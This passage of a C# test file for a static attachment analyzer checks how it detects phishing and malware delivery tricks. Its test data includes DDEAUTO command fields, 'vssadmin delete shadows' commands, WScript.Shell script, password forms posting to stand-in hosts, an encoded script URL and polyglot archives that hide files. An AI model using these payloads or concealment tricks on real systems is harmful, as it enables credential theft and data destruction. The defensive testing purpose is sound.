using System.IO.Compression;
using System.Text;
using NineLives.Core.Interfaces;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>What ordinary files score, and which delivery tricks are found.</summary>
public sealed class StaticArtifactAnalyzerTests
{
    private const string HyperlinkType = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink";
    private const string TemplateType = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate";

    public static TheoryData<string, byte[], string> OrdinaryFiles => new()
    {
        { "report.pdf", [.. "%PDF-1.7\n"u8, .. Noise(200_000), .. "\n/URI (https://www.example.org/report)\n/OpenAction [3 0 R /Fit]"u8], "PDF Document" },
        { "logo.png", [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. Noise(100_000)], "Image" },
        { "photo.jpg", [0xFF, 0xD8, 0xFF, 0xE0, .. Noise(100_000)], "Image" },
        { "letter.docx", Office(("word/_rels/document.xml.rels", Relationship(HyperlinkType, "https://www.example.org/"))), "Office Open XML Document (OOXML)" },
        { "icon.bmp", [.. "BM"u8, 0, 2, 0, 0, 0, 0, 0, 0, 54, 0, 0, 0, .. Noise(400)], "Image" },
        { "app.ico", [0, 0, 1, 0, 1, 0, 16, 16, .. Noise(400)], "Image" },
        { "text.woff2", [.. "wOF2"u8, .. Noise(400)], "Font" },
        { "photos.zip", Zip(("a.jpg", [0xFF, 0xD8, 0xFF, 0xE0, .. Noise(5000)]), ("notes/readme.txt", "hello"u8.ToArray())), "ZIP Archive" },
        { "page.html", "<!DOCTYPE html><html xmlns=\"http://www.w3.org/1999/xhtml\"><body>Hi</body></html>"u8.ToArray(), "HTML / Script Document" },
        { "notes.txt", "Meeting at ten in the main room."u8.ToArray(), "Plain Text" }
    };

    [Fact]
    public void RiskFinding_UnscoredArchiveMemberAndStoredDownloadUseUnavailable()
    {
        var archive = Analyze("a.zip", Zip(("sample.dat", Enumerable.Repeat((byte)1, 512).ToArray())));
        Assert.Contains(archive.Findings, f => f.StartsWith("Contains sample.dat (", StringComparison.Ordinal)
            && f.EndsWith("): Unknown, risk unavailable.", StringComparison.Ordinal));

        const string note = "Note from analyst: Unknown, risk 0/100.";
        var download = new PhishingInspectionResult("https://test.example", null, [], [], null, null, null, null, false, 200,
            ["The link downloads sample.dat (Unknown Binary, 1 KB): Unknown, risk 0/100.", note], 0, ThreatVerdict.Unknown, DateTimeOffset.UnixEpoch);
        Assert.Equal("The link downloads sample.dat (Unknown Binary, 1 KB): Unknown, risk unavailable.", download.Findings[0]);
        Assert.Equal(note, download.Findings[1]);
    }

    [Theory]
    [MemberData(nameof(OrdinaryFiles))]
    public void OrdinaryFile_IsBenign(string name, byte[] content, string type)
    {
        var result = Analyze(name, content);

        Assert.Equal(type, result.DetectedFileType);
        Assert.True(result.Verdict == ThreatVerdict.Benign, $"{result.RiskScore}: {string.Join(" | ", result.Findings)}");
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("w3.org") || i.Value.Contains("openxmlformats"));
    }

    /// <summary>Finding no pattern in them says little, so none of these gets an all-clear.</summary>
    public static TheoryData<string, byte[], string> NotUnderstood => new()
    {
        { "Main.class", [0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 65, .. new byte[50]], "Programs are" },
        { "tool.elf", [0x7F, .. "ELF"u8, .. new byte[50]], "Programs are" },
        { "setup.msi", [0xD0, 0xCF, 0x11, 0xE0, .. new byte[600]], "Programs are" },
        { "a.rar", [.. "Rar!"u8, 0x1A, 0x07, 0x01, 0x00, .. Noise(500)], "is damaged" },
        { "a.7z", [0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, .. Noise(500)], "is damaged" },
        { "a.cab", [.. "MSCF"u8, .. Noise(500)], "is damaged" },
        { "a.one", [0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, .. Noise(500)], "OneNote on the web" },
        { "a.docx", [0xD0, 0xCF, 0x11, 0xE0, .. new byte[600], .. Encoding.Unicode.GetBytes("EncryptedPackage")], "type of the document is not known" },
        { "smime.p7m", [0x30, 0x80, 0x06, 0x09, .. Noise(500)], "encrypted or signed" },
        { "a.dat", Noise(500), "is not known" },
        { "a.zip", Zip(("Setup.exe", [0x4D, 0x5A, .. new byte[200]])), "Setup.exe" }
    };

    [Theory]
    [MemberData(nameof(NotUnderstood))]
    public void FileThatIsNotUnderstood_IsUnknownAndNotBenign(string name, byte[] content, string reason)
    {
        var result = Analyze(name, content);

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => f.Contains(reason));
        Assert.Contains(result.WithAttachments().SelectMany(r => r.Findings), AnalysisGap.IsIn);
    }

    [Fact]
    public void DiskImage_IsReadWithItsLongNamesAndFolders()
    {
        var page = "<html><title>PayPal login</title><form action='https://collect.sign-in.example.net/p'><input type=password></form></html>"u8.ToArray();
        var image = Iso(("Invoice December 2026.lnk", Noise(3000)), ("Über uns.html", page));

        var result = Analyze("scan.iso", image);

        Assert.Equal(("ISO Disk Image", ThreatVerdict.Malicious), (result.DetectedFileType, result.Verdict));
        Assert.Equal(["Über uns.html", "Invoice December 2026.lnk"], result.Attachments!.Select(a => a.FileName));
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-017");

        // Cut off, and with a directory that contains itself
        Assert.NotEqual(ThreatVerdict.Benign, Analyze("scan.iso", image[..^3000]).Verdict);
        Assert.NotEqual(ThreatVerdict.Benign, Analyze("scan.iso", image[..(18 * 2048)]).Verdict);
    }

    [Fact]
    public void DiskImage_CannotHideFilesBehindASecondList()
    {
        var image = Iso(("setup.exe", Noise(3000)));

        // Something else in the unused beginning, a list that only claims to have long names, and one that is not read
        "ID3"u8.CopyTo(image);
        Assert.Equal("ISO Disk Image", Analyze("a.mp3", image).DetectedFileType);

        var false2 = (byte[])image.Clone();
        false2[(16 * 2048) + 90] = (byte)'Z';
        Assert.NotEmpty(Analyze("a.iso", false2).Attachments!);

        var udf = (byte[])image.Clone();
        "\0NSR02"u8.CopyTo(udf.AsSpan(17 * 2048));
        var result = Analyze("a.iso", udf);
        Assert.Contains(result.Attachments!, a => a.FileName == "setup.exe");
        Assert.Contains(result.Findings, AnalysisGap.IsIn);
    }

    /// <summary>The directory of a ZIP file is at its end, so it can have any beginning.</summary>
    [Theory]
    [InlineData("a.gif", "GIF89a\0\0\0\0", "Image")]
    [InlineData("a.mp3", "ID3\0\0\0\0", "Audio or Video")]
    [InlineData("a.txt", "Meeting at ten in the main room. ", "Plain Text")]
    public void ArchiveBehindAnotherFile_IsOpened(string name, string start, string type)
    {
        var beginning = string.Concat(Enumerable.Repeat(start, 5000 / start.Length));

        var result = Analyze(name, [.. Encoding.Latin1.GetBytes(beginning), .. Zip(("run.js", "new ActiveXObject('WScript.Shell')"u8.ToArray()))]);

        Assert.Equal(type, result.DetectedFileType);
        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
        Assert.Contains(result.Attachments!, a => a.FileName == "run.js");
        Assert.Contains(result.Findings, f => f.StartsWith("The file is of the type 'ZIP Archive' at the same time"));
    }

    /// <summary>Word and a PDF reader find what is meant for them wherever the other thing is.</summary>
    [Theory]
    [InlineData("a.doc", "%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n", "PDF Document")]
    [InlineData("a.pdf", "%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n", "PDF Document")]
    [InlineData("a.doc", "TAR", "TAR Archive")]
    [InlineData("a.doc", "ISO", "ISO Disk Image")]
    public void DocumentThatIsAnotherFileAsWell_IsReadAsBoth(string name, string other, string type)
    {
        const string start = "{\\rtf1{\\*\\x ";
        const string command = "}{\\field{\\*\\fldinst DDEAUTO cmd.exe \"/c calc\"}}}";
        byte[] file;
        if (other == "TAR")
        {
            file = [.. Tar(start, Encoding.Latin1.GetBytes($" {command}".PadRight(1024)))[1024..]];
            file = file.AsSpan().IndexOf(Encoding.Latin1.GetBytes(start)) == 0 ? file : throw new InvalidOperationException("The entry begins elsewhere.");
        }
        else if (other == "ISO")
        {
            file = [.. Iso(("notes.txt", "hello"u8.ToArray())), .. Encoding.Latin1.GetBytes(command)];
            Encoding.Latin1.GetBytes(start).CopyTo(file, 0);
        }
        else
        {
            file = Encoding.Latin1.GetBytes($"{start}{other}{command}");
        }

        var result = Analyze(name, file);

        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-020");
        Assert.Contains(result.Findings, f => f.Contains("at the same time") && f.Contains($"'{type}'") && f.Contains("Rich Text"));
    }

    /// <summary>The file is behind a picture of a button, and its name is somewhere else.</summary>
    [Fact]
    public void FilesInOneNote_AreAnalysed()
    {
        static byte[] Embedded(byte[] content) =>
            [.. new Guid("BDE316E7-2665-4511-A4C4-8D4D0B7A9EAC").ToByteArray(), .. BitConverter.GetBytes((long)content.Length), .. new byte[12], .. content, .. new Guid("71FBA722-0F79-4A0B-BB13-899256426B24").ToByteArray()];
        static byte[] Section(string page, params byte[][] files) =>
            [.. new Guid("7B5C52E4-D88C-4DA7-AEB1-5378D02996D3").ToByteArray(), .. new byte[32], .. new Guid("109ADD3F-911B-49F5-A5D0-1791EDC8AED8").ToByteArray(), .. new byte[960], .. Encoding.Unicode.GetBytes(page), .. files.SelectMany(f => f)];
        byte[] picture = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. new byte[100]];
        var script = "vssadmin delete shadows /all"u8.ToArray();

        var section = Section("\0Invoice.pdf.cmd\0See https://files.sign-in.example.net/a\0", Embedded(picture), Embedded(script));
        var result = Analyze("a.one", section);
        Assert.Equal(("OneNote Document", ThreatVerdict.Malicious), (result.DetectedFileType, result.Verdict));
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-017");
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.example.net/a");
        Assert.Equal(["Invoice.pdf.cmd", "picture"], result.Attachments!.Select(a => a.FileName));
        Assert.Equal(Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(script)), result.Attachments![0].Sha256);

        // Windows allows nearly every character in a name
        Assert.All(["Invoice #12.js", "Ana's notes.hta", "\u8BF7\u6C42.library-ms", "a%1.scr"], name =>
            Assert.Contains(Analyze("a.one", Section($"\0{name}\0", Embedded(script))).MatchedRules, r => r.RuleId == "NL-YARA-017"));
        Assert.Contains(Analyze("a.one", Section("\0HYPERLINK \"file://files.sign-in.example.net/a\"\0")).Findings, f => f.Contains("files.sign-in.example.net") && AnalysisGap.IsIn(f));
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.one", Section("\0anna@contoso.com\0www.contoso.com\0We use Node.js\0run.cmd\0")).Verdict);
        Assert.All(["scan@home.hta", "invoice.com"], name => Assert.Contains(Analyze("a.one", Section($"\0{name}\0", Embedded(script))).MatchedRules, r => r.RuleId == "NL-YARA-017"));
        Assert.Contains(Analyze("a.one", Section("\0anna@contoso.com\0scan@home.hta\0", Embedded(script))).MatchedRules, r => r.RuleId == "NL-YARA-017");
        Assert.Contains(Analyze("a.one", Section("\0no name\0", Embedded("hello"u8.ToArray()))).Findings, AnalysisGap.IsIn);

        // It is not known which of the names belongs to which file when there are more of them
        Assert.Contains(Analyze("a.one", Section("\0a.txt\0b.cmd\0", Embedded(script))).Attachments!, a => a.FileName == "embedded file");
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.one", Section("\0Our garden opens in March.\0", Embedded(picture))).Verdict);
        Assert.Contains(Analyze("a.one", section[..^30]).Findings, AnalysisGap.IsIn);
        Assert.Contains(Analyze("a.one", Section(new string('x', 2_200_000))).Findings, f => f.StartsWith("Only the first 3 MB") && AnalysisGap.IsIn(f));
    }

    /// <summary>Four bytes that metafiles have, too, do not make a picture out of a document or an unknown file.</summary>
    [Fact]
    public void MarkOfAMetafile_CountsOnlyInAMetafile()
    {
        static byte[] Marked(byte[] file)
        {
            " EMF"u8.CopyTo(file.AsSpan(40));
            return file;
        }

        var link = $@"{{\rtf1{{\*\generator {new string('R', 60)};}}{{\*\template https://template-host.sbs/a.dotm}}}}";
        Assert.Contains(Analyze("a.doc", Marked(Encoding.ASCII.GetBytes(link))).MatchedRules, r => r.RuleId == "NL-YARA-016");
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.7z", Marked([0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, .. Noise(500)])).Verdict);
        Assert.Equal("Image", Analyze("a.emf", Marked([1, 0, 0, 0, .. Noise(500)])).DetectedFileType);
    }

    /// <summary>The name decides which program opens the file, and that one only sees its own part.</summary>
    [Fact]
    public void DiskImageThatIsAZipFileAsWell_IsReadAsBothWhenItIsNamedLikeOne()
    {
        byte[] file = [.. Iso(("notes.txt", "hello"u8.ToArray())), .. Zip(("run.js", "x=1"u8.ToArray()))];

        Assert.Equal(["notes.txt", "run.js"], Analyze("a.zip", file).Attachments!.Select(a => a.FileName).Order(StringComparer.Ordinal));
        Assert.Equal("notes.txt", Assert.Single(Analyze("a.iso", file).Attachments!).FileName);

        // The end of an archive with nothing in it
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.txt", [.. Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("Our garden opens in March. ", 200))), .. "PK\u0005\u0006"u8, .. new byte[18]]).Verdict);
    }

    /// <summary>A document in a PDF is attached to it, and more of the PDF follows.</summary>
    [Fact]
    public void ArchiveAttachedToAPdf_IsNoTrick()
    {
        byte[] start = [.. "%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n"u8, .. Zip(("notes.txt", "hello"u8.ToArray()))];

        Assert.DoesNotContain(Analyze("a.pdf", [.. start, .. "\nendstream\nendobj\n%%EOF"u8]).Findings, f => f.Contains("at the same time"));
        Assert.Contains(Analyze("a.pdf", start).Findings, f => f.Contains("at the same time"));
    }

    /// <summary>Programs that do not know a kind of entry unpack it like a file.</summary>
    [Fact]
    public void UnknownEntryInATarFile_IsAFile()
    {
        var tar = Tar("a", "x"u8.ToArray());
        var file = tar[^2048..];
        Encoding.ASCII.GetBytes("run.js").CopyTo(file, 0);
        file[156] = (byte)'Z';
        "        "u8.CopyTo(file.AsSpan(148));
        Encoding.ASCII.GetBytes(Convert.ToString(file.Take(512).Sum(b => b), 8).PadLeft(6, '0') + "\0 ").CopyTo(file, 148);

        Assert.Contains(Analyze("a.tar", file).MatchedRules, r => r.RuleId == "NL-YARA-017");
    }

    /// <summary>What is stored as it is at the beginning of an archive is a file in it, and not what the archive is.</summary>
    [Fact]
    public void PdfAtTheBeginningOfAnArchive_IsAFileInIt()
    {
        var pdf = "%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n"u8.ToArray();
        var stored = Zip(("a.pdf", pdf), ("run.js", "x=1"u8.ToArray()));
        Assert.All([("a.tar", Tar("a.pdf", pdf), "TAR Archive"), ("a.zip", stored, "ZIP Archive")], ((string Name, byte[] Content, string Type) file) =>
        {
            var result = Analyze(file.Name, file.Content);
            Assert.Equal(file.Type, result.DetectedFileType);
            Assert.Contains(result.Attachments!, a => a.DetectedFileType == "PDF Document");
            Assert.DoesNotContain(result.Findings, f => f.Contains("at the same time"));
        });
    }

    /// <summary>
    /// A browser runs pages in any XML file, with any prefix and with abbreviations that the file defines, and Windows
    /// runs a script whatever it mentions.
    /// </summary>
    [Theory]
    [InlineData("a.xml", "<!-- schemas.microsoft.com/office/word/2003/wordml --><html xmlns='http://www.w3.org/1999/xhtml'><form action='https://collect.sign-in.example.net/p'><input type='password'/></form></html>")]
    [InlineData("a.xml", "<?mso-application progid='Word.Document'?><html xmlns='http://www.w3.org/1999/xhtml'><form action='https://collect.sign-in.example.net/p'><input type='password'/></form></html>")]
    [InlineData("a.xml", "<x:html xmlns:x='http://www.w3.org/1999/xhtml'><x:form action='https://collect.sign-in.example.net/p'><x:input type='password'/></x:form></x:html>")]
    [InlineData("a.xml", "<a xmlns:x='http://www.w3.org/1999/&#120;html'><x:form action='https://collect.sign-in.example.net/p'><x:input type='password'/></x:form></a>")]
    [InlineData("a.xml", "<!DOCTYPE a [<!ENTITY n 'http://www.w3.org/1999/xhtml'><!ENTITY f \"&#60;x:input type='password'/>\">]><a xmlns:x='&n;'><x:form action='https://collect.sign-in.example.net/p'>&f;</x:form></a>")]
    [InlineData("a.xml", "<w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><x:form xmlns:x='http://www.w3.org/1999/xhtml' action='https://collect.sign-in.example.net/p'><x:input type='password'/></x:form></w:wordDocument>")]
    public void PageInXml_IsReadAsAPage(string name, string content)
    {
        var result = Analyze(name, Encoding.ASCII.GetBytes($"<?xml version='1.0'?>{content}"));

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Contains(result.Findings, f => f.Contains("collect.sign-in.example.net"));
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.sign-in.example.net/p");
    }

    [Theory]
    [InlineData("a.wsf", "<job><script language='JScript'>/* schemas.microsoft.com/office/word/2003/wordml */ var u = 'aHR0cHM6Ly9maWxlcy5zaWduLWluLmV4YW1wbGUubmV0L3J1bi5waHA/aWQ9NDcxMQ==';</script></job>")]
    [InlineData("a.svg", "<!DOCTYPE svg [<!ENTITY a 'https://files.sign'><!ENTITY b '-in.example.net/run.php?id=4711'>]><svg xmlns='http://www.w3.org/2000/svg'><s:script xmlns:s='http://www.w3.org/2000/svg'>location='&a;&b;'</s:script></svg>")]
    public void ScriptInXml_IsReadAsAScript(string name, string content)
    {
        var result = Analyze(name, Encoding.ASCII.GetBytes($"<?xml version='1.0'?>{content}"));

        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.example.net/run.php?id=4711");
    }

    /// <summary>Text on a page that shows code is no code.</summary>
    [Fact]
    public void MarkupThatIsShown_IsNoMarkup()
    {
        const string book = "<html xmlns='http://www.w3.org/1999/xhtml' xmlns:e='x'><p>A form has the element &lt;input type=\"password\"&gt; and a target such as &lt;form action=\"https://files.example.org/\"&gt;. Scripts begin with &lt;script&gt;.</p></html>";

        Assert.All(["a.xhtml", "a.xml"], name => Assert.Equal(ThreatVerdict.Benign, Analyze(name, Encoding.ASCII.GetBytes(book)).Verdict));
    }

    /// <summary>Program code and notes can mention the marks of Office files.</summary>
    [Theory]
    [InlineData("a.cs", "var ns = \"http://schemas.microsoft.com/office/word/2003/wordml\"; // the namespace", "Plain Text")]
    [InlineData("a.js", "var ns = 'http://schemas.microsoft.com/office/word/2003/wordml';", "JavaScript File")]
    [InlineData("a.txt", "Word keeps macros of a web page in editdata.mso, next to filelist.xml.", "Plain Text")]
    [InlineData("a.txt", "The mail had the headers MIME-Version: 1.0 and Content-Type: multipart/related.", "Plain Text")]
    public void TextAboutOfficeFiles_StaysWhatItIs(string name, string content, string type)
    {
        var result = Analyze(name, Encoding.ASCII.GetBytes(content));

        Assert.Equal((type, ThreatVerdict.Benign), (result.DetectedFileType, result.Verdict));
    }

    /// <summary>A list in the document says what a part is, so a page can have the name of any other part.</summary>
    [Theory]
    [InlineData("word/chunk.xml", "<html><p>Please <a href='https://files.sign-in.example.net/a'>sign in</a><br></html>")]
    [InlineData("word/chunk.vml", "<!DOCTYPE html><!-- x --><html><p>Please <a href='https://files.sign-in.example.net/a'>sign in</a><br></html>")]
    [InlineData("word/chunk.bin", "\r\n{\\rtf1{\\field{\\*\\fldinst HYPERLINK \"https://files.sign-in.example.net/a\"}{\\fldrslt here}}}")]
    [InlineData("word/chunk.png", "MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=b\r\n\r\n--b\r\nContent-Type: text/html\r\n\r\n<a href='https://files.sign-in.example.net/a'>x</a>\r\n--b--")]
    [InlineData("word/chunk", "<html><p>Please <a href='https://files.sign-in.example.net/a'>sign in</a><br></html>")]
    public void PageThatADocumentTakesIn_IsRead(string part, string content)
    {
        var result = Analyze("a.docx", Office((part, Encoding.ASCII.GetBytes(content))));

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.example.net/a");
        Assert.Equal(Path.GetFileName(part), Assert.Single(result.Attachments!).FileName);
    }

    [Fact]
    public void ControlInADocument_LeavesAGap()
    {
        var control = "<ax:ocx ax:classid='{BDD1F04B-858B-11D1-B16A-00C0F0283628}' xmlns:ax='http://schemas.microsoft.com/office/2006/activeX'/>"u8.ToArray();

        Assert.Contains(Analyze("a.docx", Office(("word/activeX/activeX1.xml", control), ("word/activeX/activeX1.bin", Noise(300)))).Findings, f => f.Contains("ActiveX") && AnalysisGap.IsIn(f));
    }

    /// <summary>A few kilobytes of markup must not cost seconds for each part of a document.</summary>
    [Fact]
    public void DamagedMarkup_IsReadQuickly()
    {
        var part = Encoding.ASCII.GetBytes("<!A" + new string(' ', 60_000));
        var clock = TimeLimit.Start();

        Analyze("a.docx", Office([.. Enumerable.Range(0, 300).Select(i => ($"word/p{i}.xml", part))]));

        TimeLimit.Check(clock, seconds: 5);
    }

    /// <summary>No system has names that long, and the ending is what counts.</summary>
    [Fact]
    public void LongName_IsShortenedInTheMiddle()
    {
        var name = $"{new string('b', 5000)}.pdf.js";
        var result = Analyze(name, "new ActiveXObject('WScript.Shell')"u8.ToArray());

        Assert.Equal(255, result.FileName.Length);
        Assert.Equal("JavaScript File", result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-010");
        Assert.InRange(Analyze("a.zip", Zip((name, "x"u8.ToArray()))).Attachments![0].FileName.Length, 1, 255);
    }

    /// <summary>Programs disagree about which of several joined archives they show, so each of them counts.</summary>
    [Fact]
    public void JoinedArchives_AreAllOpened()
    {
        var harmless = Zip(("notes.txt", "Meeting at ten"u8.ToArray()));
        var script = Zip(("run.js", "new ActiveXObject('WScript.Shell')"u8.ToArray()));
        byte[] empty = [.. "PK\u0005\u0006"u8, .. new byte[18]];

        Assert.All([[.. script, .. harmless], [.. harmless, .. script], [.. script, .. empty], [.. script, .. new byte[9], .. empty]], (byte[] joined) =>
        {
            var result = Analyze("a.zip", joined);
            Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
            Assert.Contains(result.Attachments!, a => a.FileName == "run.js");
        });

        // A file that the directory does not list, and content under the name of a folder
        var two = Zip(("notes.txt", "Meeting at ten"u8.ToArray()), ("run.js", "x=1"u8.ToArray()));
        var second = two.AsSpan().LastIndexOf("PK\u0001\u0002"u8);
        var end = two.AsSpan().LastIndexOf("PK\u0005\u0006"u8);
        byte[] unlisted = [.. two.AsSpan(0, second), .. two.AsSpan(end)];
        unlisted[second + 8] = unlisted[second + 10] = 1;
        BitConverter.TryWriteBytes(unlisted.AsSpan(second + 12), BitConverter.ToUInt32(two, end + 12) - (uint)(end - second));
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.zip", unlisted).Verdict);
        Assert.Contains(Analyze("a.zip", Zip(("run.js/", "new ActiveXObject('WScript.Shell')"u8.ToArray()))).Attachments!, a => a.FileName == "run.js");

        // A program that reads from the beginning finds the script, but the directory of it is out of reach here
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.zip", [.. Zip(("run.txt", "x"u8.ToArray())), .. new byte[70_000], .. empty]).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.zip", [.. Enumerable.Repeat(harmless, 30).SelectMany(z => z)]).Verdict);
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.zip", harmless).Verdict);
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.zip", empty).Verdict);
    }

    /// <summary>A crafted attachment must not keep the email around it from becoming a case.</summary>
    [Fact]
    public void FileThatMakesTheAnalysisFail_IsUnknownAndLeavesTheOthersAlone()
    {
        Exception? reported = null;
        var analyzer = new StaticArtifactAnalyzer(new FailingExtractor(), ex => reported = ex);

        var result = analyzer.Analyze("a.zip", Zip(("bad.txt", "fail here"u8.ToArray()), ("run.js", "new ActiveXObject('WScript.Shell')"u8.ToArray())));

        Assert.IsType<InvalidOperationException>(reported);
        Assert.Equal(ThreatVerdict.Unknown, result.Attachments!.Single(a => a.FileName == "bad.txt").Verdict);
        Assert.Contains(result.Attachments!.Single(a => a.FileName == "bad.txt").Findings, f => f.StartsWith(StaticArtifactAnalyzer.StoppedFinding, StringComparison.Ordinal) && AnalysisGap.IsIn(f));
        Assert.NotEmpty(result.Attachments!.Single(a => a.FileName == "run.js").MatchedRules);
    }

    private sealed class FailingExtractor : IIocExtractor
    {
        private readonly IocExtractor _extractor = new();

        public string Defang(string value) => _extractor.Defang(value);

        public string Refang(string value) => _extractor.Refang(value);

        public string CompleteLink(string link) => _extractor.CompleteLink(link);

        public IReadOnlyList<ExtractedIoc> Extract(string? rawText, bool isProgramCode = false, bool isMessage = false) =>
            rawText?.Contains("fail here", StringComparison.Ordinal) == true ? throw new InvalidOperationException("Nobody thought of this.") : _extractor.Extract(rawText, isProgramCode, isMessage);
    }

    /// <summary>The list of parts says what each of them is. Its name and that of the main part can be written in any way.</summary>
    [Theory]
    [InlineData("[Content_Types].xml", "word/document.rdf", false)]
    [InlineData("[Content_Types].xml", "mimetype", false)]
    [InlineData("[Content_Types].xml", "word/document.foo", true)]
    [InlineData("[content_types].XML", "word/document.xml", true)]
    public void OfficePart_IsReadWhateverItIsCalled(string list, string name, bool isUtf16)
    {
        var part = "<w:document xmlns:w=\"http://x/w\"><w:p><w:r><w:instrText>DDEAUTO cmd.exe \"/c calc\"</w:instrText></w:r></w:p></w:document>";
        byte[] content = isUtf16 ? [0xFE, 0xFF, .. Encoding.BigEndianUnicode.GetBytes(part)] : Encoding.UTF8.GetBytes(part);

        Assert.Contains(Analyze("a.docx", Zip((list, "<Types/>"u8.ToArray()), (name, content))).MatchedRules, r => r.RuleId == "NL-YARA-020");
    }

    [Fact]
    public void OfficePartWithAMisleadingName_IsAFileOfItsOwn()
    {
        var project = CompoundFileWriter.Write([new("_VBA_PROJECT", new byte[100])]);

        Assert.All(["word/a.rdf", "word/a.xml", "word/a"], name =>
            Assert.Contains(Analyze("a.docx", Zip(("[Content_Types].xml", "<Types/>"u8.ToArray()), (name, project))).WithAttachments().Skip(1), a => a.MatchedRules.Any(r => r.RuleId == "NL-YARA-014")));
    }

    /// <summary>Illustrator writes drawings with abbreviations that nothing but a full XML reader understands.</summary>
    [Fact]
    public void DrawingInADocument_NeedsNotBeWellFormed()
    {
        var drawing = "<?xml version=\"1.0\"?><!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\" [<!ENTITY ns_svg \"http://www.w3.org/2000/svg\">]><svg xmlns=\"&ns_svg;\"></svg>"u8.ToArray();

        Assert.Equal(ThreatVerdict.Benign, Analyze("a.docx", Zip(("[Content_Types].xml", "<Types/>"u8.ToArray()), ("word/document.xml", "<a/>"u8.ToArray()), ("word/media/image1.svg", drawing))).Verdict);
    }

    [Fact]
    public void Drawing_BehindManyComments_IsRecognisedQuickly()
    {
        var comments = string.Concat(Enumerable.Repeat("<!--a-->", 20_000));

        Assert.Equal("Plain Text", Analyze("a.txt", Encoding.ASCII.GetBytes(comments)).DetectedFileType);
        Assert.Equal("SVG Image", Analyze("a.txt", Encoding.ASCII.GetBytes($"<?xml version='1.0'?>{comments[..400]}\n<!DOCTYPE svg> <svg>")).DetectedFileType);
    }

    [Fact]
    public void Program_WithTheHeaderOfAnotherFormat_StaysAProgram()
    {
        var program = Tar("a.png", new byte[2000]);
        "MZ"u8.CopyTo(program);
        BitConverter.GetBytes(0x400).CopyTo(program, 60);
        "PE\0\0"u8.CopyTo(program.AsSpan(0x400));

        Assert.Equal("Windows PE Executable (MZ/PE)", Analyze("a.tar", program).DetectedFileType);
        Assert.Equal("PDF Document", Analyze("a.ttf", [0, 1, 0, 0, 0, .. "%PDF-1.7 1 0 obj endobj"u8]).DetectedFileType);

        byte[] installer = [0xD0, 0xCF, 0x11, 0xE0, .. new byte[600], 0x84, 0x10, 0x0C, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, .. new byte[50]];
        Assert.All(["installer", "s.msi.", "s.dat"], name => Assert.Equal(ThreatVerdict.Unknown, Analyze(name, installer).Verdict));
    }

    [Fact]
    public void WinmailDat_IsOpenedLikeOutlookOpensIt()
    {
        static byte[] Attribute(uint id, byte[] value) => [2, .. BitConverter.GetBytes(id), .. BitConverter.GetBytes(value.Length), .. value, 0, 0];
        var script = "vssadmin delete shadows /all /quiet"u8.ToArray();
        byte[] rtf = [.. "{\\rtf1 https://body.sign-in.example.net/x}"u8];
        byte[] body = [.. BitConverter.GetBytes(rtf.Length + 12), .. BitConverter.GetBytes(rtf.Length), .. "MELA"u8, 0, 0, 0, 0, .. rtf];
        byte[] file = [0x78, 0x9F, 0x3E, 0x22, 1, 0, .. Attribute(0x00069003, body), .. Attribute(0x00069002, new byte[14]), .. Attribute(0x00018010, "run.ps1\0"u8.ToArray()), .. Attribute(0x0006800F, script),
            .. Attribute(0x00069002, new byte[14]), .. Attribute(0x0006800F, "hello"u8.ToArray())];

        var result = Analyze("winmail.dat", file);

        Assert.Equal(["message.rtf", "run.ps1", "unnamed-attachment"], result.Attachments!.Select(a => a.FileName).Order(StringComparer.Ordinal));
        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://body.sign-in.example.net/x");
        Assert.Contains(Analyze("winmail.dat", file[..^4]).Findings, AnalysisGap.IsIn);

        // A text that was made from a page is that page
        byte[] page = [.. "{\\rtf1\\ansi\\fromhtml1 {\\*\\htmltag <form action='https://collect.sign-in.example.net/p'><input type=password>}}"u8];
